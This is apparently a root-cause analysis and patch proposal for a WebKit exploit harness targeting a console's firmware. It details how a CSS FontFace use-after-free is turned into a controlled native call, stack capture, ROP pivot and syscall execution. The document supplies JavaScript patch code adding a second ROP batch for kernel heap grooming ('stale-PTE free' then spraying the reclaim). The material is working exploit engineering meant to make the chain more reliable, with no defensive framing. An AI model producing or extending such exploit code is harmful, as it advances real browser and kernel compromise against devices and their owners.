# Imperative native_call vs. a second static batch — root cause + patch

**Scope:** galberik-userland WebKit harness, firmware 14.00 probe fork. Files analysed
(read-only): `src/native/call.js`, `src/native/rop.js`, `src/native/boot.js`, `src/main.js`,
`src/core.js`, `src/userland.js`, active payload `src/poc/dce_cap62.js` + `src/poc/payload.js`.
No console, no harness edits.

---

## TL;DR VERDICT

- **Imperative `native_call` is NOT reliably fixable.** Its failure is structural, not a bug:
  it fires the controlled call **twice** (a *capture* trigger then a *call* trigger), and each
  trigger goes through the **heavy re-arm** (`arm_stage`: `setLineDash(FAKE_PROPERTIES)` +
  `configure_map_face` + `target.family=` + `pack_callback_graph`). The heavy re-arm only
  re-establishes the FontFace UAF alias while the **boot-time heap grooming is still intact**.
  Once execution leaves the boot capture/pivot window (i.e. in `poc_run` or `poc_main`), the
  freed WebKit slots have been reused, the re-plant lands elsewhere, and the fake dispatch
  either doesn't fire (`STACK_CAPTURE_NOT_EXECUTED`) or captures garbage (`NATIVE_RETURN_ADDRESS`).
- **A SECOND static batch IS feasible** and is the right fix. The boot pivot path already fires
  the controlled call **≥3 times in one tight loop** using a **light re-arm**
  (`pack_callback_graph` + `STAGE_K` only) and a **stable, validated `c1`**. Adding a 4th loop
  iteration that runs a `poc_run2()` batch — built in JS from batch‑1's results via the ARW read
  primitive — gives true multi‑step grooming (phase 1 measures/leaks, phase 2 sprays) with full
  data flow, reusing only mechanisms the console has already proven.
- **Concrete patch below: `src/native/boot.js`, ~5 edits (loop bound + a `pass===3` branch).**
  Crash‑free (the new batch pivots on the *same* in‑loop `c1`, and a non‑dispatch is a no‑op
  surfaced as `POC2 not executed`, never a fault).

---

## 1. How the controlled-call primitive works (so the failure modes are legible)

The CSS FontFace UAF makes `target` (a `FontFace`) alias the **stage** font buffer `stage_raw`.
Writing a descriptor (`target.sizeAdjust = ...`) drives WebKit's font-descriptor processing
through the attacker-packed graph in `winner_view` (`pack_callback_graph`, boot.js:77) and lands
on a fake vtable dispatch at `stage.backing + STAGE_K`. The dispatch reads three controlled words:

- `STAGE_K+0x00` = `targets.ap`   (the apply/dispatch gadget)
- `STAGE_K+0x08` = buffer/arg pointer (what the called gadget receives in rdi)
- `STAGE_K+0x10` = the function/gadget actually invoked

Two gadgets matter:
- **`capture_target`** — writes the live native RSP to `[rdi]` (→ we learn the stack pointer).
- **`pivot_target`** — `mov rsp,[rdi]; ret`-class pivot into a ROP buffer.

### Capture→call (call.js `native_call`), the imperative path
`call.js:51-67` `capture_stack()`:
```
stage_write64(stage_view, CAPTURE_MARK, 0xffffffffffffffffn);
stage_write64(stage_view, STAGE_K + 8,  stage.backing + CAPTURE_MARK);
stage_write64(stage_view, STAGE_K + 16, targets.capture_target);
trigger();                                   // TRIGGER #1 (capture)
... lo/hi = CAPTURE_MARK; if still 0xffffffff => 'STACK_CAPTURE_NOT_EXECUTED'
const saved_return = read_qword(read_memory(rsp,8,...),0);
```
`native_call` then (call.js:76-99):
```
arm();                                       // arm_stage() again (HEAVY)
const capture = capture_stack();             // TRIGGER #1
...
if (!is_code(capture.saved_return)) throw 'NATIVE_RETURN_ADDRESS';
return_slot = capture.rsp; restore = {slot:rsp, value:saved_return};
arm();                                        // arm_stage() AGAIN (HEAVY)
build_call_chain(...,return_slot, ..., restore);
trigger();                                    // TRIGGER #2 (call)
```
`build_call_chain` (rop.js:150-176) ends with `pop_rsp return_slot` + `ret`, so the call returns
by popping `saved_return` from `[return_slot]`. **This is correct only if trigger #1's RSP ==
trigger #2's RSP** (so the pivot lands back on the frame whose return address was captured) **and
if both heavy re-arms successfully re-established the alias.**

### Capture×2 → pivot (boot.js 3-pass loop), the static-batch path — THE ONE THAT WORKS
boot.js:356-403:
```
for (let pass = 0; pass < 3; ++pass) {
  pack_callback_graph(...);  stage_write64(stage_view, STAGE_K, targets.ap);   // LIGHT re-arm only
  if (pass < 2) { ...capture rsp into STAGE_MARK+pass*STRIDE... }              // TRIGGERS #1,#2
  else {
    c0=..; c1=..;  if (c0 !== c1) throw 'STACK_UNSTABLE_PRE_PIVOT';            // RSP stability proof
    stage_write64(stage_view, 0x3F00, c1); ... 0x3F08 = [c1];                  // (saved for poc_main)
    calls = [getpid, ...poc_run()];  build_call_sequence(..., c1, RESULT_OFF); // batch
  }
  target.sizeAdjust = next_size_adjust();                                       // TRIGGER (#1/#2/#3)
  restore_carrier(graph_snapshot);
}
```
Key properties that make this robust and the imperative path fragile:
1. **Light re-arm.** Inside the loop the only re-arm is `pack_callback_graph` + `STAGE_K`. The
   heavy descriptor churn (`setLineDash(FAKE_PROPERTIES)`, `configure_map_face`, `target.family=`)
   is done **once before the loop** (boot.js:311-321) while the groom is fresh. `arm_stage`
   (call.js:11-19) re-does **all** of it, **twice per call**.
2. **Proven RSP stability.** `c0 === c1` across passes 0,1 proves consecutive triggers from the
   identical loop body land at an identical native RSP. The pivot (pass 2) reuses that `c1`.
3. **Clean return with no restore needed.** `build_call_sequence` ends `pop_rsp c1; ret`
   (rop.js:140). The ROP chain lives in the ROP region (`ROP_H..ROP_LIMIT`, 0x4000..0x13c00) and
   **never touches the native stack slot `[c1]`**, so `[c1]` still holds the real return address;
   `ret` returns cleanly. (That is why `build_call_sequence` has no `restore` step while
   `build_call_chain` does — the imperative path has to paper over frame mismatch that the loop
   path simply never creates.)

---

## 2. Root cause of the two observed failures

### (a) `native_call` in `poc_run` → `STACK_CAPTURE_NOT_EXECUTED` / `NATIVE_RETURN_ADDRESS`
`poc_run` is called *during* pass‑2 build (boot.js:380), i.e. mid‑way through the one working
trigger window, and any `native_call` it issues goes through `arm_stage` (**heavy**) twice and
fires its own `trigger()`. Two things go wrong:
- The heavy re‑arm's `setLineDash(FAKE_PROPERTIES)`/`configure_map_face`/`target.family=` churn
  re‑plants the fake graph into freed WebKit objects. The *exact* freed slots that aliased the
  stage at boot have since been reused, so the re‑plant lands elsewhere → the descriptor write
  either doesn't dispatch the fake call (`CAPTURE_MARK` stays `0xffffffff…` →
  `STACK_CAPTURE_NOT_EXECUTED`) or dispatches to a wrong object and captures a non‑code RSP/return
  (`is_code(saved_return)` false → `NATIVE_RETURN_ADDRESS`).
- It is also re‑entrant with the boot loop that is in the middle of composing pass 2.

### (b) `native_call` in `poc_main` with `forced_slot=c1 + forced_restore={c1, [c1]}` → args beacon, then crash
`poc_main` runs *after* the loop (boot.js:423). `c1`/`[c1]` were captured from the **pivot‑pass
frame** (saved at `0x3F00`/`0x3F08`, boot.js:375‑377). `forced_slot` skips the fresh capture, so
the call fires its single trigger **on `poc_main`'s own, different native frame**, pivots to the
ROP buffer, runs the syscall (args are register‑loaded → your args beacon prints), then executes
`pop_rsp c1; ret` → **jumps rsp to the stale pivot‑pass stack address and `ret`s to the stale
`saved_return` (0x813b7cbf3) with poc_main's register/stack context**. The target code resumes
mid‑function with wrong rbp/locals/callee‑saved state → WebProcess crash. The args beacon proves
the forward half runs; the stale‑frame return is the fault. (`0x3F00/0x3F08` reuse is a dead end:
a capture is frame‑specific and cannot be transplanted onto a different trigger's frame.)

**Why "broken everywhere incl. poc_main" even on the *normal* capture path:** the normal path in
`poc_main` still uses the heavy double re‑arm of (a). Outside the boot groom window it fails the
same way (`NATIVE_RETURN_ADDRESS` / `CAPTURE_RETRY_EXHAUSTED` in the older retry‑loop build — see
`src/poc/reach_sweep.js:3`, `14.22/finding-gpu-exec-CONFIRMED.md:92‑93`). The earlier
`dce_errnotest.js`/`sc_enum.js` comments that assumed poc_main native calls work were written
before this was measured and are wrong.

**Conclusion:** imperative `native_call` depends on (i) heavy re‑arm succeeding outside the boot
groom and (ii) two separate triggers sharing one frame. Neither holds post‑window. Fixing it
would mean re‑grooming the UAF from scratch each call — not minimal, and not what the primitive
is shaped for.

---

## 3. Feasible fix: a second pivot batch inside the proven loop (option b)

The second batch reuses **only** proven mechanisms: light re‑arm, the stable in‑loop `c1`, the
untouched `[c1]` clean return, and `build_call_sequence`. Data flow is available because between
passes JS can read **any** result via the ARW primitive: batch‑1 syscall returns land at
`RESULT_OFF` in the stage (which aliases `stage_raw`, read by `stage_view.getUint32`), and any
GPU‑leaked kernel data in the userland DST buffer is read by `read32`. So batch 2 is built in JS
from batch 1's observed values — exactly the "memory‑pressure‑then‑spray" sequencing wanted.

Proven dispatch count is ≥3 (passes 0,1,2). A 4th dispatch is `[INFERENCE]` but uses the identical
loop body (so the same stable `c1`) and the same light re‑arm; and it is **crash‑free even if the
4th dispatch is dead**, because the pivot uses the in‑loop `c1` (not a stale one) and a
non‑dispatch leaves `RESULT_OFF2` seeded → surfaced as `POC2 not executed`, never a fault.

### PATCH — `src/native/boot.js` (propose; do not apply here)

**Edit 1 — loop header (currently boot.js:356).** Add batch‑2 plumbing and extend the loop by one
pass only when a `poc_run2` is defined:
```js
    const have_poc2 = typeof poc_run2 === 'function';
    const RESULT_OFF2 = RESULT_OFF + 0x1000;   // batch-2 result slots: 0x15000..0x16000 (ROP ends 0x13c00, heap @0x18000)
    let poc_calls2 = 0;
    for (let pass = 0; pass < (have_poc2 ? 4 : 3); ++pass) {
```
(replaces `for (let pass = 0; pass < 3; ++pass) {`)

**Edit 2 — pivot branch header (currently boot.js:364).** Scope the existing batch‑1 block to
pass 2 only:
```js
      } else if (pass === 2) {
```
(replaces `} else {`)

**Edit 3 — add the pass‑3 branch (insert immediately before the `}` that closes the pivot block,
currently boot.js:394, i.e. right after `build_call_sequence(stage, targets, calls, c1, RESULT_OFF);`):**
```js
      } else {
        // PASS 3: SECOND static batch, built in JS from batch-1 results (multi-step grooming:
        // phase-1 measure/leak, phase-2 spray). Reuses the SAME light re-arm (pack_callback_graph +
        // STAGE_K done at loop top), the SAME validated c1 (stack depth is identical every iteration,
        // proven by c0===c1 across passes 0,1), and the SAME clean return ([c1] untouched by the ROP
        // region). batch-1 result slots were already read above; batch 2 writes to RESULT_OFF2.
        const results1 = [];
        for (let i = 0; i < poc_calls; i++) {
          const lo = stage_view.getUint32(RESULT_OFF + i * 8, true);
          const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
          results1.push((BigInt(hi) << 32n) | BigInt(lo));
        }
        const calls2 = [{ rax: SYSCALL.getpid, address: targets.syscall_wrapper, args: [] }];
        try {
          const plan2 = poc_run2(results1);   // poc_run2 may also read32(DST) etc. for GPU-leaked data
          if (plan2 !== null && plan2 !== undefined) {
            if (!Array.isArray(plan2)) throw new Error('POC_PLAN2');
            for (const call of plan2) {
              if (!call || !Number.isSafeInteger(call.address) || !Array.isArray(call.args)) throw new Error('POC_CALL2');
              calls2.push(call);
            }
          }
        } catch (poc_error2) {
          beacon('POC_ERR2', String((poc_error2 && poc_error2.message) || poc_error2).slice(0, 100));
        }
        poc_calls2 = calls2.length;
        for (let index = 0; index < calls2.length; index++) seed_result(RESULT_OFF2 + index * 8);
        build_call_sequence(stage, targets, calls2, c1, RESULT_OFF2);
      }
```
No change to the `PC_PRE` beacon or `target.sizeAdjust = next_size_adjust()` fire (boot.js:396‑399):
pass 3 reports `mode=pivot`, `target=pivot_target`, which is correct.

**Edit 4 — batch‑2 result beacon + liveness check (insert after the existing
`if (poc_calls > 1) { ... }` block, currently ends ~boot.js:415):**
```js
    if (poc_calls2 > 1) {
      const b2_lo = stage_view.getUint32(RESULT_OFF2 + 8, true);
      const b2_hi = stage_view.getUint32(RESULT_OFF2 + 12, true);
      const executed2 = !(b2_lo === CHAIN_SENTINEL_LO && b2_hi === CHAIN_SENTINEL_HI);
      beacon('POC2', executed2 ? 'ret=0x' + hex32(b2_hi) + hex32(b2_lo) : 'not executed');
      flush_beacons();
    }
```
`POC2 not executed` is the crash‑free signal that the 4th dispatch did not fire (if it ever
doesn't); `POC2 ret=…` confirms batch 2 ran.

### Payload side (user writes, in e.g. `src/poc/dce_cap62.js` alongside `poc_run`)
```js
function poc_run2(results1) {
  // results1[k] = batch-1 syscall returns (BigInt). GPU-leaked kernel data: read32(Number(DST)+off).
  // Example: batch 1 did the stale-PTE free + measured/leaked; batch 2 now sprays the reclaim with
  // a value that depended on batch 1 (the whole point — impossible in a single static batch).
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args }, extra || {});
  const c = [];
  // ...build phase-2 calls using results1 / read32(DST)...
  return c;
}
```

### Why this won't crash
- Pivot uses the **in‑loop** `c1`, validated `c0===c1` in pass 2; the loop body is byte‑identical
  each iteration so the native RSP at pass 3's trigger equals `c1`.
- The ROP chain for batch 2 is rebuilt from `ROP_H` (batch 1 already executed) and still ends
  `pop_rsp c1; ret`; `[c1]` was never written by any batch, so the return is clean — the same
  reason batch 1 returns cleanly and `poc_main` runs today.
- `RESULT_OFF2=0x15000` is above `ROP_LIMIT` (0x13c00) and below `HEAP_OFFSET` (0x18000); batch‑1
  slots at `RESULT_OFF=0x14000` are read **before** batch 2 is built, and batch 2 never overwrites
  them, so the existing `PIVOT_POST`/`POC` beacons stay valid.
- Build‑time JS churn in pass 3 (poc_run2's mallocs + a few BigInts) is the same class the loop
  already tolerates for pass 2's `poc_run`, and is bracketed by the existing
  `restore_carrier(graph_snapshot)` + `carrier_matches` guard.

### Residual risk / how to confirm cheaply on console
- **[INFERENCE]** the 4th `sizeAdjust` dispatch fires. Proven ≥3. First console run: look for
  `POC2 ret=…` (works) vs `POC2 not executed` (4th dispatch dead → no crash, just no batch 2).
- If `POC2 not executed` recurs, add a belt‑and‑suspenders re‑capture pass between the two pivots
  (capture→verify the fresh rsp still `=== c1` before firing batch 2); make the loop 5 passes:
  `capture, capture, pivot1, capture(verify c1), pivot2`. This stays crash‑free and only fires
  batch 2 when the window is confirmed live. Not included in the minimal patch because `c1`
  stability is already proven in‑loop and the `POC2` beacon already gates observability.

---

## Evidence index (exact anchors)
- Heavy vs light re‑arm: `call.js:11-19` (`arm_stage`) vs boot loop `boot.js:357-358`; heavy
  descriptor churn once at `boot.js:311-321`.
- Two‑trigger imperative path: `call.js:51-67` (capture), `call.js:84-99` (arm×2 + call),
  `rop.js:150-176` (`build_call_chain` with `restore`).
- Working static pivot: `boot.js:356-403`; stability check `boot.js:369-372`; clean‑return layout
  `rop.js:138-141` (`build_call_sequence` ends `pop_rsp c1; mount_pivot`, no `[c1]` write).
- Stale‑frame crash inputs saved for the forced path: `boot.js:375-377` (`0x3F00`/`0x3F08`).
- Measured "dead everywhere" prior: `src/poc/reach_sweep.js:3`, `14.22/finding-gpu-exec-CONFIRMED.md:92-93`.
- Layout constants: `rop.js:3-13` (`ROP_H=0x4000`, `ROP_LIMIT=0x13c00`), `boot.js:11` (`RESULT_OFF=0x14000`),
  `arena.js:2` (`HEAP_OFFSET=0x18000`).
